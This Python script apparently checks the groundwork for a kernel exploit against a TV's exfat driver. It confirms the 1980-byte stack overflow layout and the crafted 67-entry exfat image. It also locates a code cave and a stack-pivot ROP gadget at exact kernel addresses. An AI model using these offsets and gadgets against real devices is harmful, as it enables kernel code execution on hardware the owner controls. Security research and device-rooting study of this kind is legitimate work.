#!/usr/bin/env python3
"""Pre-flight self-check.  Exit 0 only if every check passes.  Stdlib only.

    selfcheck.py [uImage] [exfat_core.ko] [exfat_fs.ko]

Defaults to backups/artifacts/.  The checks, in order:

  artifacts        sha256 of the recovered kernel and module
  trigger model    simloop span, exfatgen build
  mapping          uImage header, pointer test, and every USB-EXPLOIT.md §4
                   address at the VA as written (mapping_test.verify)
  cave             bounds and zero fill
  driver frame     the frame layout and the live `ip`, read from the module bytes
  1420             derived from exfat_fs.ko, and how far a 1980-byte overflow
                   reaches relative to the top of the kernel stack (printed)
  fallback pivot   the __mmap_switched gadget and one link (pivot_scan)

History so nobody re-learns it: the first version of this file read the kernel
at `VA - 0xc0008000` without stripping the uImage header and asserted the first
session's "corrected" addresses, cave and retraction.  It printed ALL CHECKS
PASS while every kernel address in it was 0x40 too high.  Every kernel access
now goes through kernelimage.KernelImage.
"""
import contextlib
import hashlib
import importlib.util
import io
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
ARTIFACTS = os.path.join(HERE, "..", "backups", "artifacts")
from kernelimage import (  # noqa: E402
    OP_ADD, OP_SUB, KernelImage, branch_target, dp_imm, dp_reg, exported_symbols, ldm, mov, push,
)
from komodule import KernelModule  # noqa: E402

SHA256 = {
    "uImage-2743.bin": "72b2673e1e7b200cd3640a929e52609548e6e2e36e6d09923589d9cc6cf56453",
    "exfat_core.ko": "9905f0dd05deac7431b4e004288e9960ad6150a1f0959ea0506cc20ccc763d48",
    "exfat_fs.ko": "ecba9abb41246e94310c1f4cefb887e54a3c7f554220e747b71715a0fb6cff42",
}
CAVE = (0xC0008358, 0xC0009000)          # 3240 zero bytes, USB-EXPLOIT.md §4
PIVOT = 0xC00096C8                       # __mmap_switched: mov sp, ip ; ...

ok = True


def chk(name, cond, msg=""):
    global ok
    print(("  PASS  " if cond else "  FAIL  ") + name + (": " + msg if msg else ""))
    ok = ok and bool(cond)


def load(mod):
    spec = importlib.util.spec_from_file_location(mod, os.path.join(HERE, mod + ".py"))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def artifact(name, override):
    if override:
        return override
    return os.path.join(ARTIFACTS, name)


def main(argv):
    kernel_path = artifact("uImage-2743.bin", argv[1] if len(argv) > 1 else None)
    module_path = artifact("exfat_core.ko", argv[2] if len(argv) > 2 else None)
    fs_path = artifact("exfat_fs.ko", argv[3] if len(argv) > 3 else None)

    print("=== lab-exfat self-check ===")
    print("-- artifacts")
    for path, name in ((kernel_path, "uImage-2743.bin"), (module_path, "exfat_core.ko"),
                       (fs_path, "exfat_fs.ko")):
        expected = SHA256[name]
        if not os.path.exists(path):
            chk("sha256 " + name, False, "MISSING")
            continue
        with open(path, "rb") as handle:
            digest = hashlib.sha256(handle.read()).hexdigest()
        chk("sha256 " + name, digest == expected, digest[:16] + "...")

    print("-- trigger model")
    sim = load("simloop")
    chk("simloop span(67)", sim.span(67) == 1980,
        "span=%d, iterations=%d" % (sim.span(67), 67 - 1))
    gen = load("exfatgen")
    with contextlib.redirect_stdout(io.StringIO()):
        image = gen.build_image()
    chk("exfatgen builds", len(image) == 8388608, "%d bytes" % len(image))
    entries = gen.entry_set("X", 67, 2, 4096)
    chk("entry set n=67", entries[0][1] == 67 and len(entries) == 68,
        "primary byte[1]=%d, %d entries" % (entries[0][1], len(entries)))

    if not os.path.exists(kernel_path):
        print("\n=== FAILURES ABOVE (no kernel image) ===")
        return 1
    kernel = KernelImage(kernel_path)

    print("-- mapping and USB-EXPLOIT.md §4 table")
    for passed, label, detail in load("mapping_test").verify(kernel):
        chk(label, passed, detail)

    print("-- cave")
    start = None
    runs = []
    for va in range(0xC0008000, 0xC0018000, 4):
        zero = kernel.word(va) == 0
        if zero and start is None:
            start = va
        elif not zero and start is not None:
            runs.append((start, va))
            start = None
    longest = max(runs, key=lambda run: run[1] - run[0])
    chk("cave is 3240 zero bytes at 0x%08x" % CAVE[0], longest == CAVE,
        "%d B at 0x%08x" % (longest[1] - longest[0], longest[0]))
    inside = {name: va for name, va in (("DEST", 0xC00083D8), ("SAVE_IP", 0xC0008D00),
                                        ("FAKE_SP", 0xC0008E00), ("copy frame", 0xC0008400))}
    chk("DEST/SAVE_IP/FAKE_SP/copy frame inside the cave and zero",
        all(CAVE[0] <= va < CAVE[1] and kernel.word(va) == 0 for va in inside.values()),
        " ".join("%s=0x%08x" % item for item in inside.items()))
    chk("code resumes at the cave end", kernel.prologue(CAVE[1]),
        "0x%08x: %08x %08x" % (CAVE[1], kernel.word(CAVE[1]), kernel.word(CAVE[1] + 4)))

    print("-- driver frame (exfat_core.ko)")
    module = KernelModule(module_path)
    function = "ffsReadDir"
    chk("ffsReadDir prologue", module.words(function, 0, 4) == [
        mov(12, 13), push([4, 5, 6, 7, 8, 9, 10, 11, 12, 14, 15]),
        dp_imm(OP_SUB, 11, 12, 4), dp_imm(OP_SUB, 13, 13, 0x26C)],
        "mov ip, sp ; push {r4-r11,fp,ip,lr,pc} ; sub fp, ip, #4 ; sub sp, sp, #0x26c")
    chk("ffsReadDir epilogue", module.words(function, 0x40, 2) == [
        dp_imm(OP_SUB, 13, 11, 0x28), ldm([4, 5, 6, 7, 8, 9, 10, 11, 13, 15])],
        "sub sp, fp, #0x28 ; ldm sp, {r4-r11,fp,sp,pc}")
    chk("uniname is fp-560, passed in r3 to the fs-ops table slot +0x1c",
        module.words(function, 0x3A4, 1) == [dp_imm(OP_SUB, 3, 11, 0x230)]
        and module.words(function, 0x3BC, 4) == [0xE59AC080, 0xE58D1000,
                                                 dp_imm(OP_SUB, 1, 11, 0x254), 0xE59C401C]
        and module.word(function, 0x3CC) == 0xE12FFF34,
        "0x2a14 sub r3, fp, #0x230 ... 0x2a38 ldr r4, [ip, #0x1c] ; 0x2a3c blx r4")
    refs = module.references("exfat_get_uni_name_from_ext_entry")
    chk("overflow function is reached only through the table",
        len(refs) == 1 and refs[0][0] == ".data", str(refs))
    chk("success path sets ip = r7 + 0x310 and reaches the epilogue without a call",
        module.word(function, 0x588) == dp_imm(OP_ADD, 12, 7, 0x310)
        and module.words(function, 0x58C, 12) == [
            dp_imm(OP_ADD, 4, 8, 1), 0xE51B2248, 0xE1A05FC4, 0xE14C00F8,
            0xE51B1278, 0xE1A03E58, 0xE14145F8, 0xE5013050,
            0xE501204C, 0xE59A007C, 0xE2900000, 0x13A00001]
        and branch_target(0x2C2C, module.word(function, 0x5BC)) == 0x26B0,
        "0x2bf8 add ip, r7, #0x310 ; ... ; 0x2c08 strd r0, r1, [ip, #-8] ; "
        "0x2c2c b 0x26b0")
    overflow = "exfat_get_uni_name_from_ext_entry"
    chk("overflow loop: n-1 elements, 30 bytes each, each to its own slot, stop at NUL",
        module.words(overflow, 0x88, 2) == [0xE0254593, dp_imm(OP_SUB, 5, 5, 0x1E)]
        and module.words(overflow, 0xA8, 4) == [mov(3, 4), dp_imm(OP_ADD, 4, 4, 0x1E),
                                                 mov(1, 0), 0xE1F120B2]
        and module.words(overflow, 0xBC, 1) == [0xE0C320B2]
        and branch_target(0x1C8C, module.word(overflow, 0xC8)) == 0x1C78,
        "mla r5, r3, r5, r4 ; sub r5, r5, #0x1e ; mov r3, r4 ; add r4, r4, #0x1e ; "
        "ldrh r2, [r1, #2]! ; strh r2, [r3], #2")
    chk("simloop slots match the frame (uniname = fp-560, r4 at fp-40, pc at fp-4)",
        sim.SLOTS[520] == "saved r4" and sim.SLOTS[556] == "saved pc"
        and 560 - 40 == 520 and 560 - 4 == 556)

    print("-- the 1420 figure and the room above it (exfat_fs.ko + kernel)")
    if os.path.exists(fs_path):
        fs = KernelModule(fs_path)
        iterate = "exfat_iterate"
        chk("exfat_iterate: push {r4-r11,fp,ip,lr,pc} ; sub fp, ip, #4 ; sub sp, sp, #0x36c",
            fs.words(iterate, 0, 4) == [mov(12, 13), push([4, 5, 6, 7, 8, 9, 10, 11, 12, 14, 15]),
                                        dp_imm(OP_SUB, 11, 12, 4), dp_imm(OP_SUB, 13, 13, 0x36C)])
        base, _size, shndx = fs.symbol(iterate)
        reloc = fs.relocs.get((shndx, base + 0xB0))
        chk("exfat_iterate passes de = fp-0x36c to FsReadDir at +0xb0",
            fs.word(iterate, 0xA0) == dp_imm(OP_SUB, 1, 11, 0x36C)
            and fs.word(iterate, 0xB0) & 0x0F000000 == 0x0B000000
            and reloc is not None and reloc[1] == 28
            and fs._symbol_name(reloc[0]) == "FsReadDir")
        # sp at the call = fp - 40 (the 11-register push) - 0x36c, so de - sp = 40.
        # ffsReadDir's entry sp is that sp - 32 (FsReadDir's 8-register push), its fp is
        # entry sp - 4, uniname is fp - 560, and ip = de + 0x310 on the success path.
        call_sp = 0
        de = call_sp + 40
        fp_ffs = call_sp - 32 - 4
        uniname = fp_ffs - 560
        ip = de + 0x310
        chk("ip = uniname + 1420 on this TV's modules", ip - uniname == 1420,
            f"de = sp+{de - call_sp}, uniname = sp{uniname:+d}, ip = sp{ip:+d}")
        from stack_margin import OVERFLOW_PAST_ITERATE_ENTRY, S_FRAME_SIZE, call_sites, frame_of
        iterate_dir = exported_symbols(kernel)["iterate_dir"]
        _s, f1 = frame_of(kernel, iterate_dir)
        for site in call_sites(kernel, iterate_dir):
            start, f0 = frame_of(kernel, site)
            room = S_FRAME_SIZE + f0 + f1
            margin = room - OVERFLOW_PAST_ITERATE_ENTRY
            print(f"       caller 0x{start:08x} (frame {f0}) + iterate_dir ({f1}) + pt_regs "
                  f"({S_FRAME_SIZE}) = {room} bytes above exfat_iterate; a 1980-byte overflow "
                  f"ends {OVERFLOW_PAST_ITERATE_ENTRY} above it: "
                  + (f"margin {margin:+d}" if margin >= 0 else f"OVERRUNS the stack top by {-margin} bytes"))

    print("-- fallback pivot")
    chk("__mmap_switched gadget at 0x%08x" % PIVOT, kernel.words(PIVOT, 4) == [
        mov(13, 12), 0xE59AC010, dp_reg(OP_ADD, 12, 12, 10), mov(15, 12)],
        "mov sp, ip ; ldr ip, [sl, #0x10] ; add ip, ip, sl ; mov pc, ip")
    landing = 0xC0534888
    chk("link: [0xc0534898] == 0 lands on ldmia sp!, {r4, pc} at 0xc0534888",
        kernel.word(0xC0534898) == 0
        and (0xC0534898 + kernel.word(0xC0534898) - 0x10) == landing
        and kernel.word(landing) == ldm([4, 15], w=1))

    print("\n=== %s ===" % ("ALL CHECKS PASS" if ok else "FAILURES ABOVE"))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main(sys.argv))
